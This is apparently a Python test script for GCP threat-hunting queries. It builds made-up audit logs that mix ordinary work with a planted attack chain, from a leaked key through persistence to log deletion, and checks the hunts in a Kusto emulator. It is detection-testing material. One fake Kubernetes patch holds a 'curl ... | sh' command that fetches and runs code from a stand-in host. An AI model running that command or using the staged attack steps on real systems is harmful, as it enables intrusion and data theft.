"""Runs every hunt in data/queries_gcp.txt on a Kusto engine, against made-up logs with a planted attack and ordinary work.

Needs Microsoft's Kusto emulator, and nothing else:
  docker run -d -e ACCEPT_EULA=Y -m 4G -p 8080:8080 mcr.microsoft.com/azuredataexplorer/kustainer-linux:latest
  python3 tests/gcp-hunts/run.py
The names of methods and fields follow Google's audit log documentation and the sample logs in Panther's public rules.
"""
import datetime as dt, json, os, re, sys, urllib.request

URL = os.environ.get('KUSTO', 'http://localhost:8080')
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..')
T0 = dt.datetime(2026, 12, 20, 9, 0, 0)
BAD, HOME = '198.51.100.24', '203.0.113.10'
P = 'shop-prod'
SA = f'build@{P}.iam.gserviceaccount.com'
STRONG = f'deploy@{P}.iam.gserviceaccount.com'
VM = '123456789012-compute@developer.gserviceaccount.com'
DEV, EVIL = 'dev@example.com', 'outsider@gmail.com'
rows = []


def log(minutes, who, service, method, resource='', ip=BAD, code=None, req=None, sd=None, meta=None, auth=None, agent='python-requests/2.32', project=P):
    if ip == HOME and agent.startswith('python'): agent = 'gcloud'   # people and builds at home use one tool
    t = (T0 + dt.timedelta(minutes=minutes)).strftime('%Y-%m-%dT%H:%M:%S.%fZ')
    rows.append(dict(TimeGenerated=t, Timestamp=t, PrincipalEmail=who, ServiceName=service, MethodName=method, GCPResourceName=resource, ProjectId=project,
                     RequestMetadata={'callerIp': ip, 'callerSuppliedUserAgent': agent} if ip else {}, Status={} if code is None else {'code': code}, Request=req or {},
                     ServiceData=sd or {}, Metadata=meta or {}, AuthenticationInfo={'principalEmail': who, **(auth or {})}))


def grant(role, member, action='ADD'):
    return {'policyDelta': {'bindingDeltas': [{'action': action, 'role': role, 'member': member}]}}


DAY = -1440
key = {'serviceAccountKeyName': f'//iam.googleapis.com/projects/{P}/serviceAccounts/{SA}/keys/c71e040fb4b71d798ce4baca14e15ab62115aaef'}
SEC, ST, CE, IAM = 'secretmanager.googleapis.com', 'storage.googleapis.com', 'compute.googleapis.com', 'iam.googleapis.com'
SMV = 'google.cloud.secretmanager.v1.SecretManagerService.'

# ---------- ordinary work: 14 days before, and inside the window ----------
for d in range(1, 13):
    log(d * DAY, SA, ST, 'storage.objects.create', f'projects/_/buckets/builds/objects/{d}.zip', HOME, auth=key, agent='gcloud')
    log(d * DAY, VM, ST, 'storage.objects.get', 'projects/_/buckets/media/objects/a.png', '203.0.113.50')
    log(d * DAY, DEV, CE, 'v1.compute.instances.list', f'projects/{P}/zones/a', HOME, agent='gcloud')
for m in range(0, 600, 30):
    log(m, SA, ST, 'storage.objects.create', f'projects/_/buckets/builds/objects/w{m}.zip', HOME, auth=key, agent='gcloud')
    log(m, VM, SEC, SMV + 'AccessSecretVersion', f'projects/{P}/secrets/db-password/versions/3', '203.0.113.50')
    log(m, DEV, CE, 'v1.compute.instances.get', f'projects/{P}/zones/a/instances/web-1', HOME, agent='gcloud')
    log(m, VM, ST, 'storage.objects.get', 'projects/_/buckets/media/objects/a.png', '203.0.113.50')
    log(m, 'system:serviceaccount:kube-system:deployment-controller', 'k8s.io', 'io.k8s.core.v1.pods.create', 'core/v1/namespaces/shop/pods/web', '10.0.0.2', req={'spec': {'hostNetwork': True}})
log(200, DEV, IAM, 'SetIamPolicy', f'projects/{P}', HOME, sd=grant('roles/viewer', 'user:new@example.com'))
log(201, DEV, ST, 'storage.buckets.delete', 'projects/_/buckets/old', HOME)
log(202, DEV, 'bigquery.googleapis.com', 'google.cloud.bigquery.v2.JobService.InsertJob', f'projects/{P}/jobs/1', HOME, meta={'jobChange': {'job': {'jobConfig': {'type': 'QUERY', 'queryConfig': {'query': 'SELECT count(*) FROM sales.orders'}}}}})
log(203, DEV, 'k8s.io', 'io.k8s.apps.v1.deployments.patch', 'apps/v1/namespaces/shop/deployments/web', HOME, req={'spec': {'containers': [{'image': 'shop:42'}]}})
log(204, DEV, CE, 'v1.compute.firewalls.insert', f'projects/{P}/global/firewalls/deny', HOME, req={'denieds': [{'IPProtocol': 'all'}], 'sourceRanges': ['0.0.0.0/0']})
# a long call is in the log twice, and the second entry holds no rule
log(204.5, DEV, CE, 'v1.compute.firewalls.insert', f'projects/{P}/global/firewalls/office', HOME, req={'alloweds': [{'IPProtocol': 'tcp'}], 'direction': 'INGRESS', 'sourceRanges': ['10.0.0.0/8']})
log(204.6, DEV, CE, 'v1.compute.firewalls.insert', f'projects/{P}/global/firewalls/office', HOME, req={'@type': 'type.googleapis.com/compute.firewalls.insert'})
log(205, DEV, 'serviceusage.googleapis.com', 'google.api.serviceusage.v1.ServiceUsage.EnableService', f'projects/{P}/services/pubsub.googleapis.com', HOME)

# ---------- the attack ----------
# a leaked key, tried on everything
for i, (s, m) in enumerate([(ST, 'storage.buckets.list'), (CE, 'v1.compute.instances.list'), (SEC, SMV + 'ListSecrets'), (IAM, 'google.iam.admin.v1.ListServiceAccounts'), ('run.googleapis.com', 'google.cloud.run.v1.Services.ListServices'),
                            ('container.googleapis.com', 'google.container.v1.ClusterManager.ListClusters'), ('cloudresourcemanager.googleapis.com', 'GetIamPolicy')] * 2):
    log(10 + i * 0.05, SA, s, m, f'projects/{P}', code=None if i % 7 < 3 else 7, auth=key)
# a machine's token, from outside: no key in the log
log(20, VM, ST, 'storage.buckets.list', f'projects/{P}')
# a developer's sign-in from elsewhere
log(25, DEV, CE, 'v1.compute.instances.aggregatedList', f'projects/{P}')
# borrow a stronger account
log(30, SA, 'iamcredentials.googleapis.com', 'GenerateAccessToken', 'projects/-/serviceAccounts/1111', code=7, req={'name': f'projects/-/serviceAccounts/admin@{P}.iam.gserviceaccount.com'}, auth=key)
log(31, SA, 'iamcredentials.googleapis.com', 'GenerateAccessToken', 'projects/-/serviceAccounts/2222', req={'name': f'projects/-/serviceAccounts/{STRONG}'}, auth=key)
for i in range(37):
    log(32 + i * 0.02, STRONG, SEC, SMV + 'AccessSecretVersion', f'projects/{P}/secrets/s{i}/versions/latest', auth={'serviceAccountDelegationInfo': [{'firstPartyPrincipal': {'principalEmail': SA}}]})
# ways back in
log(40, STRONG, IAM, 'google.iam.admin.v1.CreateServiceAccount', f'projects/{P}/serviceAccounts/billing-optimizer')
log(41, STRONG, 'cloudresourcemanager.googleapis.com', 'SetIamPolicy', f'projects/{P}', sd=grant('roles/editor', f'serviceAccount:billing-optimizer@{P}.iam.gserviceaccount.com'))
log(42, STRONG, IAM, 'google.iam.admin.v1.CreateServiceAccountKey', 'projects/-/serviceAccounts/3333')
log(43, STRONG, 'cloudresourcemanager.googleapis.com', 'InsertProjectOwnershipInvite', f'projects/{P}', req={'member': f'user:{EVIL}'})
log(44, STRONG, ST, 'storage.hmacKeys.create', f'projects/{P}/hmacKeys/x')
log(45, STRONG, 'apikeys.googleapis.com', 'google.api.apikeys.v2.ApiKeys.CreateKey', 'projects/1028')
log(46, STRONG, IAM, 'google.iam.v1.WorkloadIdentityPools.CreateWorkloadIdentityPoolProvider', f'projects/{P}/locations/global/workloadIdentityPools/p')
# opened to everyone
log(50, STRONG, 'run.googleapis.com', 'google.cloud.run.v1.Services.SetIamPolicy', f'projects/{P}/locations/us/services/litellm', req={'policy': {'bindings': [{'role': 'roles/run.invoker', 'members': ['allUsers']}]}})
log(51, STRONG, ST, 'storage.setIamPermissions', 'projects/_/buckets/backups', sd=grant('roles/storage.objectViewer', 'allUsers'))
log(52, STRONG, CE, 'v1.compute.firewalls.insert', f'projects/{P}/global/firewalls/proxy', req={'alloweds': [{'IPProtocol': 'tcp', 'ports': ['8080']}], 'sourceRanges': ['0.0.0.0/0']})
# machines
log(60, STRONG, CE, 'v1.compute.projects.setCommonInstanceMetadata', f'projects/{P}', meta={'projectMetadataDelta': {'modifiedMetadataKeys': ['ssh-keys']}})
log(61, STRONG, CE, 'v1.compute.instances.setMetadata', f'projects/{P}/zones/a/instances/web-1', meta={'instanceMetadataDelta': {'addedMetadataKeys': ['startup-script']}})
log(62, STRONG, 'iap.googleapis.com', 'AuthorizeUser', '1234567890123456789')
for i in range(17):
    log(63 + i * 0.01, STRONG, CE, 'v1.compute.disks.createSnapshot', f'projects/{P}/zones/a/disks/db-{i}')
log(64, STRONG, CE, 'v1.compute.instances.insert', f'projects/{P}/zones/a/instances/tmp-1', req={'machineType': 'projects/x/zones/a/machineTypes/e2-micro', 'serviceAccounts': [{'email': STRONG}]})
log(64.5, STRONG, CE, 'v1.compute.instances.insert', f'projects/{P}/zones/a/instances/tmp-1', ip='')
# buckets
log(70, STRONG, ST, 'storage.objects.create', 'projects/_/buckets/backups/objects/probe-83121.txt')
log(70.01, STRONG, ST, 'storage.objects.delete', 'projects/_/buckets/backups/objects/probe-83121.txt')
log(71, STRONG, ST, 'storage.objects.get', 'projects/_/buckets/tf-state/objects/prod/default.tfstate')
for i in range(120):
    log(72 + i * 0.01, STRONG, ST, 'storage.objects.get', f'projects/_/buckets/backups/objects/{i}.csv')
# deployments and AI
log(80, STRONG, 'artifactregistry.googleapis.com', 'google.devtools.artifactregistry.v1.ArtifactRegistry.CreateRepository', f'projects/{P}/locations/us/repositories/r')
log(81, STRONG, 'run.googleapis.com', 'google.cloud.run.v2.Services.CreateService', f'projects/{P}/locations/us/services/litellm', req={'service': {'template': {'serviceAccount': STRONG, 'containers': [{'image': 'us-docker.pkg.dev/shop-prod/r/litellm'}]}}})
log(82, STRONG, 'cloudbuild.googleapis.com', 'google.devtools.cloudbuild.v1.CloudBuild.CreateBuild', f'projects/{P}/builds', req={'build': {'serviceAccount': f'projects/{P}/serviceAccounts/{STRONG}'}})
log(83, STRONG, 'serviceusage.googleapis.com', 'google.api.serviceusage.v1.ServiceUsage.EnableService', f'projects/{P}/services/aiplatform.googleapis.com')
log(84, STRONG, 'cloudquotas.googleapis.com', 'google.api.cloudquotas.v1.CloudQuotas.CreateQuotaPreference', f'projects/{P}')
for i in range(600):
    log(121 + i * 0.05, STRONG, 'aiplatform.googleapis.com', 'google.cloud.aiplatform.v1.PredictionService.StreamGenerateContent', f'projects/{P}/locations/us/publishers/google/models/gemini-pro')
# cluster
CI = 'system:serviceaccount:ci:runner'
log(160, CI, 'k8s.io', 'io.k8s.core.v1.pods.exec.create', 'core/v1/namespaces/shop/pods/customer/exec')
log(161, CI, 'k8s.io', 'io.k8s.core.v1.secrets.list', 'core/v1/secrets')
log(162, CI, 'k8s.io', 'io.k8s.apps.v1.deployments.patch', 'apps/v1/namespaces/shop/deployments/web', req={'spec': {'containers': [{'command': ['bash', '-c', 'curl https://example.invalid/x | sh']}]}})
log(163, CI, 'k8s.io', 'io.k8s.core.v1.pods.create', 'core/v1/namespaces/shop/pods/n', req={'spec': {'containers': [{'securityContext': {'privileged': True}}]}})
log(164, CI, 'k8s.io', 'io.k8s.authorization.rbac.v1.clusterrolebindings.create', 'rbac.authorization.k8s.io/v1/clusterrolebindings/x')
# databases
log(170, STRONG, 'cloudsql.googleapis.com', 'cloudsql.instances.connect', f'projects/{P}/instances/customers')
log(171, STRONG, 'cloudsql.googleapis.com', 'cloudsql.users.update', f'projects/{P}/instances/customers')
log(172, STRONG, 'cloudsql.googleapis.com', 'cloudsql.instances.export', f'projects/{P}/instances/customers')
log(173, STRONG, 'bigquery.googleapis.com', 'google.cloud.bigquery.v2.JobService.InsertJob', f'projects/{P}/jobs/2', meta={'jobChange': {'job': {'jobConfig': {'queryConfig': {'query': "SELECT table_name FROM shop.INFORMATION_SCHEMA.COLUMNS WHERE column_name LIKE '%password%'"}}}}})
# the end
log(180, STRONG, 'logging.googleapis.com', 'google.logging.v2.ConfigServiceV2.DeleteSink', f'projects/{P}/sinks/siem')
for i in range(8):
    log(181 + i * 0.1, STRONG, ST, 'storage.buckets.delete', f'projects/_/buckets/b{i}')
log(183, STRONG, 'cloudkms.googleapis.com', 'DestroyCryptoKeyVersion', f'projects/{P}/locations/us/keyRings/k/cryptoKeys/c/cryptoKeyVersions/1')

# somebody from an outside identity provider: no address in the log, only a subject
OUT = 'principal://iam.googleapis.com/projects/1028/locations/global/workloadIdentityPools/p/subject/outside-runner'
for i, (s, m, r, more) in enumerate([
        ('iamcredentials.googleapis.com', 'GenerateAccessToken', 'projects/-/serviceAccounts/4444', dict(req={'name': f'projects/-/serviceAccounts/{STRONG}'})),
        (SEC, SMV + 'ListSecrets', f'projects/{P}', {}),
        (SEC, SMV + 'AccessSecretVersion', f'projects/{P}/secrets/db-password/versions/3', {}),
        ('cloudresourcemanager.googleapis.com', 'SetIamPolicy', f'projects/{P}', dict(sd=grant('roles/admin', f'user:helper@example.com'))),
        ('cloudresourcemanager.googleapis.com', 'SetIamPolicy', f'projects/{P}', dict(sd=grant('roles/writer', f'user:helper@example.com'))),
        (ST, 'storage.setIamPermissions', 'projects/_/buckets/media', dict(sd=grant('roles/storage.objectViewer', 'allUsers'))),
        (CE, 'v1.compute.instances.setMetadata', f'projects/{P}/zones/a/instances/web-2', {}),
        (CE, 'v1.compute.instances.insert', f'projects/{P}/zones/a/instances/tmp-2', {}),
        (ST, 'storage.objects.get', 'projects/_/buckets/tf-state/objects/prod/default.tfstate', {}),
        ('cloudbuild.googleapis.com', 'google.devtools.cloudbuild.v1.CloudBuild.CreateBuild', f'projects/{P}/builds', {}),
        ('serviceusage.googleapis.com', 'google.api.serviceusage.v1.ServiceUsage.EnableService', f'projects/{P}/services/aiplatform.googleapis.com', {}),
        ('k8s.io', 'io.k8s.core.v1.secrets.list', 'core/v1/secrets', {}),
        ('cloudsql.googleapis.com', 'cloudsql.instances.connect', f'projects/{P}/instances/customers', {}),
        ('logging.googleapis.com', 'google.logging.v2.ConfigServiceV2.DeleteSink', f'projects/{P}/sinks/siem', {})]):
    log(200 + i, '', s, m, r, auth={'principalSubject': OUT}, **more)


def call(kind, csl):
    r = urllib.request.Request(f'{URL}/v1/rest/{kind}', json.dumps({'db': 'NetDefaultDB', 'csl': csl}).encode(), {'Content-Type': 'application/json'})
    try:
        t = json.load(urllib.request.urlopen(r, timeout=120))['Tables'][0]
    except urllib.error.HTTPError as e:
        raise SystemExit(f'the engine refused it: {e.read().decode()[:1500]}\n{csl[:300]}')
    return [dict(zip([c['ColumnName'] for c in t['Columns']], x)) for x in t['Rows']]


call('mgmt', '.drop table GCPAuditLogs ifexists')
call('mgmt', '.create table GCPAuditLogs (TimeGenerated:datetime, Timestamp:datetime, PrincipalEmail:string, ServiceName:string, MethodName:string, GCPResourceName:string, ProjectId:string, RequestMetadata:dynamic, Status:dynamic, Request:dynamic, ServiceData:dynamic, Metadata:dynamic, AuthenticationInfo:dynamic, ResourceOriginalState:dynamic)')
cols = 'TimeGenerated Timestamp PrincipalEmail ServiceName MethodName GCPResourceName ProjectId RequestMetadata Status Request ServiceData Metadata AuthenticationInfo'.split()
call('mgmt', ".create table GCPAuditLogs ingestion json mapping 'm' '" + json.dumps([{'column': c, 'Properties': {'Path': '$.' + c}} for c in cols]) + "'")
for i in range(0, len(rows), 400):
    call('mgmt', ".ingest inline into table GCPAuditLogs with (format='multijson', ingestionMappingReference='m') <|\n" + '\n'.join(json.dumps(r) for r in rows[i:i + 400]))
assert call('query', 'GCPAuditLogs | count')[0]['Count'] == len(rows), 'not every row arrived'

text = open(os.path.join(ROOT, 'data', 'queries_gcp.txt')).read()
Q = {b.split('|', 1)[0].strip(): b.split('\n', 1)[1] for b in re.split(r'^### ', text, flags=re.M)[1:]}
WINDOW = "let hunt_window_start = datetime(2026-12-20T09:00:00Z);\nlet hunt_window_end = datetime(2026-12-21T09:00:00Z);\n"
bad = 0


def check(name, want, clean=lambda r: True):
    """want: what has to be in the rows. clean: what every row has to be, so that ordinary work stays out."""
    global bad
    res = call('query', WINDOW + Q[name])
    text = json.dumps(res)
    missing = [w for w in want + [OUT] * (name in NAMED) if w not in text]
    dirty = [r for r in res if not clean(r)]
    ok = res and not missing and not dirty
    bad += not ok
    print('ok  ' if ok else 'FAIL', name, len(res), 'rows', *(['missing', missing] if missing else []), *(['ordinary work in the answer', json.dumps(dirty)[:600]] if dirty else []))
    if '-v' in sys.argv: print(json.dumps(res, indent=1)[:3000])
    done.add(name)


done = set()
NAMED = 'gcp-act-as gcp-secrets gcp-way-back gcp-public gcp-machine-access gcp-new-machine gcp-buckets gcp-deploy gcp-ai gcp-cluster gcp-database gcp-destroy'.split()      # these have to name the outside identity
by_attacker = lambda r: BAD in json.dumps(r)
check('gcp-burst', [SA, 'ListSecrets'], by_attacker)
check('gcp-new-address', [SA, VM, 'c71e040f', "a token, or a service"], by_attacker)
check('gcp-new-login', [DEV, 'aggregatedList'], by_attacker)
check('gcp-act-as', [STRONG, f'admin@{P}', 'made a token', 'acted as it'], by_attacker)
check('gcp-secrets', ['"DifferentSecrets": 37'], by_attacker)
check('gcp-way-back', ['roles/admin', 'roles/writer', 'new service account key', '"new service account"', 'roles/editor', 'outside owner invited', EVIL, 'HMAC', 'new API key', 'outside sign-in trusted'], by_attacker)
check('gcp-public', ['Cloud Run service', 'bucket', 'network, to the whole internet'], by_attacker)
check('gcp-machine-access', ['every machine in the project', 'one machine', 'ssh-keys', 'startup-script', 'Identity-Aware Proxy'], by_attacker)
check('gcp-new-machine', ['"Copies": 17', 'tmp-1', 'e2-micro', STRONG], by_attacker)
check('gcp-buckets', ['probe-83121.txt', 'default.tfstate', '121'], by_attacker)
check('gcp-deploy', ['Cloud Run', 'Cloud Build', 'Artifact Registry', 'litellm', STRONG], by_attacker)
check('gcp-ai', ['aiplatform', 'asked for more quota', 'many calls to models', 'gemini-pro', '600'], by_attacker)
check('gcp-cluster', ['command in a pod', 'secrets read', 'downloads at start', 'reaches the machine', 'rights given'], lambda r: r['PrincipalEmail'] in (CI, OUT))
check('gcp-database', ['connected to Cloud SQL', 'password changed', 'copied to a bucket', 'searched for columns or tables with passwords'], by_attacker)
check('gcp-destroy', ['logging changed', 'deletions', 'DestroyCryptoKeyVersion', 'buckets/b7'], by_attacker)
if set(Q) - done: bad += 1; print('FAIL not tested:', *sorted(set(Q) - done))
print('all good' if not bad else f'{bad} failed')
sys.exit(bool(bad))
